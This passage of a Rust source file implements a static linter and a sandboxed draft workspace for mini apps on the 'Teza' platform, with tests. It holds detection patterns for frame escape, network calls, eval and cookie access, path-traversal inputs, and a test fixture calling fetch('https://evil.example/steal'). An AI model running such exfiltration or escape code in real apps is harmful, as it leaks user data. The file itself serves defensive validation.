                        .trim_start();
                    if val.starts_with("http://")
                        || val.starts_with("https://")
                        || val.starts_with("//")
                    {
                        return true;
                    }
                }
            }
        }
        i += 1;
    }
    false
}

fn has_external_css_import(lower_line: &str) -> bool {
    if !lower_line.contains("@import") {
        return false;
    }
    lower_line.contains("http://") || lower_line.contains("https://") || lower_line.contains("\"//") || lower_line.contains("'//")
}

fn contains_forbidden_parent_access(line: &str) -> bool {
    let trimmed = line.trim_start();
    if trimmed.starts_with("//") || trimmed.starts_with("/*") || trimmed.starts_with('*') {
        return false;
    }
    const PATTERNS: &[&str] = &[
        "window.parent",
        "window['parent']",
        "window[\"parent\"]",
        "self.parent",
        "globalThis.parent",
        "parent.postMessage",
        "window.top",
        "window['top']",
        "window[\"top\"]",
        "top.postMessage",
        "window.opener",
        "frameElement",
    ];
    PATTERNS.iter().any(|p| line.contains(p))
}

fn contains_raw_fetch_or_network_api(line: &str) -> bool {
    let trimmed = line.trim_start();
    if trimmed.starts_with("//") || trimmed.starts_with("/*") || trimmed.starts_with('*') {
        return false;
    }
    if line.contains("XMLHttpRequest")
        || line.contains("new WebSocket")
        || line.contains("new EventSource")
        || line.contains("sendBeacon(")
    {
        return true;
    }

    // Detect `fetch(` or `window.fetch(` / `globalThis.fetch(` / `self.fetch(`
    // while explicitly allowing `Teza.net.fetch(`.
    let bytes = line.as_bytes();
    let mut i = 0;
    while i + 5 <= bytes.len() {
        if &bytes[i..i + 5] == b"fetch" {
            let mut j = i + 5;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'(' {
                let prefix = &line[..i];
                let prev_char = prefix.chars().next_back();
                let is_ident_continue = prev_char
                    .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_' || c == '$');
                if !is_ident_continue {
                    let allowed_sdk_fetch = prefix.trim_end().ends_with("Teza.net.")
                        || prefix.trim_end().ends_with("net.");
                    if !allowed_sdk_fetch {
                        // Also catch `window.fetch(`, `globalThis.fetch(`, `self.fetch(`, or bare `fetch(`.
                        let is_dot = prev_char == Some('.');
                        let is_global_dot = prefix.trim_end().ends_with("window.")
                            || prefix.trim_end().ends_with("globalThis.")
                            || prefix.trim_end().ends_with("self.");
                        if !is_dot || is_global_dot {
                            return true;
                        }
                    }
                }
            }
        }
        i += 1;
    }
    false
}

fn contains_dynamic_code_exec(line: &str) -> bool {
    let trimmed = line.trim_start();
    if trimmed.starts_with("//") || trimmed.starts_with("/*") || trimmed.starts_with('*') {
        return false;
    }
    if line.contains("new Function(") {
        return true;
    }
    let bytes = line.as_bytes();
    let mut i = 0;
    while i + 4 <= bytes.len() {
        if &bytes[i..i + 4] == b"eval" {
            let prev = if i > 0 { Some(bytes[i - 1]) } else { None };
            let prev_ident = prev.is_some_and(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'$' || b == b'.');
            let mut j = i + 4;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            if !prev_ident && j < bytes.len() && bytes[j] == b'(' {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn contains_direct_web_storage(line: &str) -> bool {
    let trimmed = line.trim_start();
    if trimmed.starts_with("//") || trimmed.starts_with("/*") || trimmed.starts_with('*') {
        return false;
    }
    line.contains("localStorage") || line.contains("sessionStorage") || line.contains("document.cookie")
}

fn check_manifest_permission_usage(
    manifest: &MiniAppManifest,
    path: &str,
    line_no: usize,
    line: &str,
    warnings: &mut Vec<DraftValidationIssue>,
) {
    let checks = [
        ("Teza.net.fetch(", MiniAppPermission::NetFetch, "net:fetch"),
        ("Teza.groupDb.", MiniAppPermission::GroupDb, "group:db"),
        ("Teza.group.", MiniAppPermission::GroupInfo, "group:info"),
        (
            "Teza.chat.postSummary(",
            MiniAppPermission::ChatPostSummary,
            "chat:post_summary",
        ),
        (
            "Teza.chat.postImage(",
            MiniAppPermission::ChatPostSummary,
            "chat:post_summary",
        ),
        (
            "Teza.ui.exportCsv(",
            MiniAppPermission::UiExportCsv,
            "ui:export_csv",
        ),
        (
            "Teza.composer.insertText(",
            MiniAppPermission::ComposerInsert,
            "composer:insert",
        ),
    ];
    for (needle, perm, perm_name) in checks {
        if line.contains(needle) && !manifest.has_permission(perm) {
            warnings.push(issue(
                ValidationSeverity::Warning,
                "UNDECLARED_PERMISSION_USAGE",
                path,
                Some(line_no),
                format!(
                    "Mã nguồn gọi '{needle}' nhưng manifest.json chưa khai báo quyền '{perm_name}'."
                ),
            ));
        }
    }
    for needle in [
        "Teza.ui.exportXlsx(",
        "Teza.ui.copyImage(",
        "Teza.ui.exportImage(",
    ] {
        if line.contains(needle)
            && !manifest.has_permission(MiniAppPermission::UiExportXlsx)
            && !manifest.has_permission(MiniAppPermission::UiExportCsv)
        {
            warnings.push(issue(
                ValidationSeverity::Warning,
                "UNDECLARED_PERMISSION_USAGE",
                path,
                Some(line_no),
                format!(
                    "Mã nguồn gọi '{needle}' nhưng manifest.json chưa khai báo quyền 'ui:export_xlsx' (hoặc 'ui:export_csv')."
                ),
            ));
        }
    }
}

/// Validates a draft project identifier (`^[a-z0-9][a-z0-9._-]{1,63}$`, no `..`, no reserved names).
pub fn validate_draft_id(draft_id: &str) -> Result<()> {
    let bytes = draft_id.as_bytes();
    if bytes.len() < 2 || bytes.len() > 64 {
        bail!("draft_id phải có độ dài từ 2 đến 64 ký tự (nhận được '{draft_id}')");
    }
    if !(bytes[0].is_ascii_lowercase() || bytes[0].is_ascii_digit()) {
        bail!("draft_id phải bắt đầu bằng [a-z0-9]");
    }
    for &b in &bytes[1..] {
        if !(b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'.' || b == b'-' || b == b'_') {
            bail!("draft_id chỉ được chứa [a-z0-9._-], không hợp lệ: '{draft_id}'");
        }
    }
    if draft_id.contains("..") || draft_id.ends_with('.') || draft_id.ends_with('-') {
        bail!("draft_id chứa cấu trúc không an toàn: '{draft_id}'");
    }
    if is_windows_reserved_device_name(draft_id) {
        bail!("draft_id trùng tên thiết bị dành riêng của Windows: '{draft_id}'");
    }
    Ok(())
}

fn check_allowed_draft_extension(rel_path: &str) -> Result<()> {
    check_allowed_asset_extension(rel_path)
}

fn ensure_no_symlink_in_existing_ancestors(path: &Path) -> Result<()> {
    let mut current = PathBuf::new();
    for comp in path.components() {
        current.push(comp);
        if current.exists() {
            let meta = fs::symlink_metadata(&current)?;
            if meta.file_type().is_symlink() {
                bail!(
                    "Phát hiện symlink không an toàn trên đường dẫn vùng nháp: {}",
                    current.display()
                );
            }
        }
    }
    Ok(())
}

fn ensure_no_symlink_on_path(root: &Path, target: &Path) -> Result<()> {
    let rel = target
        .strip_prefix(root)
        .map_err(|_| anyhow!("Đường dẫn vượt ra ngoài thư mục gốc vùng nháp AI"))?;
    let mut cur = root.to_path_buf();
    for comp in rel.components() {
        cur.push(comp);
        if cur.exists() {
            let meta = fs::symlink_metadata(&cur)?;
            if meta.file_type().is_symlink() {
                bail!("Từ chối symlink bên trong vùng nháp Mini App: {}", cur.display());
            }
        }
    }
    Ok(())
}

fn collect_draft_files(
    root: &Path,
    current: &Path,
    files: &mut BTreeMap<String, Vec<u8>>,
    total_bytes: &mut u64,
    latest_ms: &mut i64,
) -> Result<()> {
    let mut entries: Vec<fs::DirEntry> = fs::read_dir(current)?.collect::<std::io::Result<Vec<_>>>()?;
    entries.sort_by_key(|e| e.file_name());

    for entry in entries {
        let path = entry.path();
        let meta = fs::symlink_metadata(&path)?;
        if meta.file_type().is_symlink() {
            bail!("Từ chối symlink trong bản nháp: {}", path.display());
        }
        let m_ms = modified_ms(&meta);
        if m_ms > *latest_ms {
            *latest_ms = m_ms;
        }
        if meta.is_dir() {
            collect_draft_files(root, &path, files, total_bytes, latest_ms)?;
            continue;
        }
        if !meta.is_file() {
            continue;
        }
        if files.len() >= MAX_DRAFT_FILES {
            bail!("Bản nháp vượt quá giới hạn tối đa {MAX_DRAFT_FILES} tệp");
        }
        let file_len = meta.len();
        if file_len > MAX_DRAFT_SINGLE_FILE_BYTES {
            bail!(
                "Tệp '{}' vượt quá giới hạn đơn tệp {} MiB",
                path.display(),
                MAX_DRAFT_SINGLE_FILE_BYTES / (1024 * 1024)
            );
        }
        let next_total = total_bytes
            .checked_add(file_len)
            .ok_or_else(|| anyhow!("Tràn bộ đếm dung lượng bản nháp"))?;
        if next_total > MAX_DRAFT_TOTAL_BYTES {
            bail!(
                "Tổng dung lượng bản nháp vượt quá {} MiB",
                MAX_DRAFT_TOTAL_BYTES / (1024 * 1024)
            );
        }

        let rel = path
            .strip_prefix(root)
            .map_err(|_| anyhow!("Đường dẫn vượt ra ngoài thư mục bản nháp"))?;
        let rel_posix = rel
            .components()
            .map(|c| c.as_os_str().to_string_lossy().into_owned())
            .collect::<Vec<_>>()
            .join("/");
        let bytes = fs::read(&path)?;
        if (bytes.len() as u64) > MAX_DRAFT_SINGLE_FILE_BYTES
            || total_bytes.saturating_add(bytes.len() as u64) > MAX_DRAFT_TOTAL_BYTES
        {
            bail!("Dung lượng tệp '{rel_posix}' thay đổi vượt quá giới hạn an toàn");
        }
        *total_bytes += bytes.len() as u64;
        files.insert(rel_posix, bytes);
    }
    Ok(())
}

fn modified_ms(meta: &fs::Metadata) -> i64 {
    meta.modified()
        .ok()
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_millis() as i64)
        .unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn unique_temp_dir(label: &str) -> PathBuf {
        let mut dir = std::env::temp_dir();
        let nanos = std::time::SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos();
        dir.push(format!("teza-miniapp-drafts-{label}-{}-{nanos}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn draft_workspace_locks_paths_and_lists_reads_writes() {
        let data_dir = unique_temp_dir("crud");
        let ws = DraftWorkspace::from_data_dir(&data_dir);

        // Path traversal & invalid draft_ids are strictly rejected.
        for bad_id in ["../escape", "a", "BAD_UPPER", "con", "a/b", "ends-"] {
            assert!(ws.write_draft_file(bad_id, "index.html", "x").is_err());
        }
        for bad_rel in ["../outside.txt", "/abs.html", "C:/win.js", "a\\b.js", "evil.exe"] {
            assert!(ws.write_draft_file("my-draft", bad_rel, "x").is_err());
        }

        // Valid write/read/list cycle.
        ws.write_draft_file(
            "my-draft",
            "manifest.json",
            r#"{
                "schemaVersion": 1,
                "id": "vn.teza.my-draft",
                "name": "Bản nháp thử",
                "version": "1.0.0",
                "scope": "personal",
                "placements": ["side-panel"],
                "entry": "index.html",
                "permissions": ["theme:read", "storage:local"]
            }"#,
        )
        .unwrap();
        ws.write_draft_file(
            "my-draft",
            "index.html",
            r#"<!doctype html><html><head><link rel="stylesheet" href="teza-app://_sdk/teza-ui.css"></head><body><script src="app.js" defer></script></body></html>"#,
        )
        .unwrap();
        ws.write_draft_file("my-draft", "app.js", "Teza.local.get('k');").unwrap();

        let listed = ws.list_drafts().unwrap();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].draft_id, "my-draft");
        assert_eq!(listed[0].manifest_id.as_deref(), Some("vn.teza.my-draft"));
        assert_eq!(listed[0].file_count, 3);

        let read_back = ws.read_draft_file("my-draft", "app.js").unwrap();
        assert_eq!(read_back, "Teza.local.get('k');");

        let report = ws.validate_draft("my-draft").unwrap();
        assert!(report.valid, "errors: {:?}", report.errors);
        assert!(report.warnings.is_empty(), "warnings: {:?}", report.warnings);

        // P1-4: Oversized file dropped directly on disk is refused before full read.
        let oversized_path = ws.draft_dir("my-draft").unwrap().join("huge.txt");
        let f = File::create(&oversized_path).unwrap();
        f.set_len(MAX_DRAFT_SINGLE_FILE_BYTES + 1).unwrap();
        assert!(ws.validate_draft("my-draft").is_err());

        let _ = fs::remove_dir_all(&data_dir);
    }

    #[test]
    fn static_linter_catches_cdn_tauri_parent_raw_fetch_and_eval() {
        let mut files = BTreeMap::new();
        files.insert(
            "manifest.json".into(),
            br#"{
                "schemaVersion": 1,
                "id": "vn.teza.bad-draft",
                "name": "Bad Draft",
                "version": "1.0.0",
                "scope": "personal",
                "placements": ["side-panel"],
                "entry": "index.html",
                "permissions": ["theme:read"]
            }"#
            .to_vec(),
        );
        files.insert(
            "index.html".into(),
            br#"<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="https://cdn.example.com/tailwind.min.css">
  <script
    src="https://unpkg.com/vue@3"></script>
</head>
<body><script src="app.js"></script></body>
</html>"#
                .to_vec(),
        );
        files.insert(
            "app.js".into(),
            br#"
const x = window.__TAURI__;
window.parent.postMessage('hi', '*');
fetch('https://evil.example/steal');
eval('1+1');
localStorage.setItem('a', 'b');
"#
            .to_vec(),
        );

        let report = validate_draft_file_map("bad-draft", &files);
        assert!(!report.valid);
        let codes: Vec<&str> = report.errors.iter().map(|e| e.code.as_str()).collect();
        assert!(codes.contains(&"EXTERNAL_CDN_LINK"), "{codes:?}");
        assert!(codes.contains(&"EXTERNAL_CDN_SCRIPT"), "{codes:?}");
        assert!(codes.contains(&"FORBIDDEN_TAURI_GLOBAL"), "{codes:?}");
        assert!(codes.contains(&"FORBIDDEN_PARENT_ACCESS"), "{codes:?}");
        assert!(codes.contains(&"FORBIDDEN_RAW_FETCH"), "{codes:?}");
        assert!(codes.contains(&"FORBIDDEN_DYNAMIC_EXEC"), "{codes:?}");

        let warn_codes: Vec<&str> = report.warnings.iter().map(|w| w.code.as_str()).collect();
        assert!(warn_codes.contains(&"DIRECT_WEB_STORAGE"), "{warn_codes:?}");
        assert!(warn_codes.contains(&"MISSING_TEZA_UI_CSS"), "{warn_codes:?}");
    }

    #[test]
    fn static_linter_allows_teza_net_fetch_with_permission() {
        let mut files = BTreeMap::new();
        files.insert(
            "manifest.json".into(),
            br#"{
                "schemaVersion": 1,
                "id": "vn.teza.net-ok",
                "name": "Net OK",
                "version": "1.0.0",
                "scope": "personal",
                "placements": ["side-panel"],
                "entry": "index.html",
                "permissions": ["theme:read", "net:fetch"],
                "networkAllowlist": ["https://api.example.com"]
            }"#
            .to_vec(),
        );
        files.insert(
            "index.html".into(),
            br#"<!doctype html><html><head><link rel="stylesheet" href="teza-app://_sdk/teza-ui.css"></head><body><script src="app.js"></script></body></html>"#
                .to_vec(),
        );
        files.insert(
            "app.js".into(),
            br#"Teza.net.fetch('https://api.example.com/status');"#.to_vec(),
        );

        let report = validate_draft_file_map("net-ok", &files);
        assert!(report.valid, "errors: {:?}", report.errors);
        assert!(report.warnings.is_empty(), "warnings: {:?}", report.warnings);
    }

    #[test]
    fn fork_builtin_overtime_creates_valid_custom_draft_and_blocks_builtin_id() {
        use crate::miniapps::builtins::{get_builtin_miniapp, BUILTIN_ID_OVERTIME_REGISTER};

        let data_dir = unique_temp_dir("fork-builtin");
        let ws = DraftWorkspace::from_data_dir(&data_dir);
        let ot = get_builtin_miniapp(BUILTIN_ID_OVERTIME_REGISTER).unwrap();
        let ot_manifest = ot.manifest().unwrap();
        let files = ot.to_file_map();

        // 1. Default fork rewrites builtin ID, keeps all 5 assets, and passes static validation.
        let forked = ws
            .fork_from_file_map(
                &files,
                ot.id,
                &ot_manifest.version,
                "builtin",
                true,
                &ForkDraftOptions::default(),
            )
            .unwrap();
        assert_eq!(forked.draft_id, "overtime-register-edit");
        assert_eq!(forked.manifest_id, "vn.custom.overtime-register");
        assert_eq!(forked.manifest_version, "1.0.0");
        assert!(forked.manifest_id_rewritten);
        assert!(forked.manifest_name.ends_with("(Tùy chỉnh)"));
        assert_eq!(forked.file_count, 5);
        assert!(forked.files.contains(&"app.js".to_string()));
        assert!(forked.files.contains(&"style.css".to_string()));

        let report = ws.validate_draft(&forked.draft_id).unwrap();
        assert!(report.valid, "forked builtin failed validation: {:?}", report.errors);

        // 2. Second default fork auto-picks unique suffix without clobbering first draft.
        let forked2 = ws
            .fork_from_file_map(
                &files,
                ot.id,
                &ot_manifest.version,
                "builtin",
                true,
                &ForkDraftOptions::default(),
            )
            .unwrap();
        assert_eq!(forked2.draft_id, "overtime-register-edit-2");

        // 3. Explicit collision without overwrite fails closed.
        let dup_err = ws.fork_from_file_map(
            &files,
            ot.id,
            &ot_manifest.version,
            "builtin",
            true,
            &ForkDraftOptions {
                draft_id: Some("overtime-register-edit".into()),
                overwrite: false,
                ..Default::default()
            },
        );
        assert!(dup_err.is_err());

        // 4. Explicit builtin ID override fails closed.
        let builtin_id_err = ws.fork_from_file_map(
            &files,
            ot.id,
            &ot_manifest.version,
            "builtin",
            true,
            &ForkDraftOptions {
                draft_id: Some("overtime-override".into()),
                new_app_id: Some(BUILTIN_ID_OVERTIME_REGISTER.into()),
                ..Default::default()
            },
        );
        assert!(builtin_id_err.is_err());

        // 5. Overwrite cleans stale extra files in the target draft.
        ws.write_draft_file(&forked.draft_id, "stale.js", "console.log('old');")
            .unwrap();
        let overwritten = ws
            .fork_from_file_map(
                &files,
                ot.id,
                &ot_manifest.version,
                "builtin",
                true,
                &ForkDraftOptions {
                    draft_id: Some(forked.draft_id.clone()),
                    overwrite: true,
                    ..Default::default()
                },
            )
            .unwrap();
        assert!(!overwritten.files.contains(&"stale.js".to_string()));
        assert!(ws.read_draft_file(&forked.draft_id, "stale.js").is_err());

        let _ = fs::remove_dir_all(&data_dir);
    }

    #[test]
    fn fork_custom_app_preserves_id_and_bumps_patch_semver() {
        let data_dir = unique_temp_dir("fork-custom");
        let ws = DraftWorkspace::from_data_dir(&data_dir);
        let mut files = BTreeMap::new();
        files.insert(
            "manifest.json".into(),
            r#"{
                "schemaVersion": 1,
                "id": "vn.acme.leave-tracker",
                "name": "Theo dõi nghỉ phép",
                "version": "1.2.3",
                "scope": "group",
                "placements": ["side-panel"],
                "entry": "index.html",
                "permissions": ["theme:read", "group:db"],
                "networkAllowlist": []
            }"#
            .as_bytes()
            .to_vec(),
        );
        files.insert(
            "index.html".into(),
            br#"<!doctype html><html><head><link rel="stylesheet" href="teza-app://_sdk/teza-ui.css"></head><body><script src="app.js" defer></script></body></html>"#
                .to_vec(),
        );
        files.insert("app.js".into(), br#"Teza.groupDb.list('leaves');"#.to_vec());

        let forked = ws
            .fork_from_file_map(
                &files,
                "vn.acme.leave-tracker",
                "1.2.3",
                "group_binding",
                false,
                &ForkDraftOptions::default(),
            )
            .unwrap();
        assert_eq!(forked.draft_id, "leave-tracker-edit");
        assert_eq!(forked.manifest_id, "vn.acme.leave-tracker");
        assert_eq!(forked.manifest_name, "Theo dõi nghỉ phép");
        assert_eq!(forked.manifest_version, "1.2.4");
        assert!(!forked.manifest_id_rewritten);

        let _ = fs::remove_dir_all(&data_dir);
    }
}
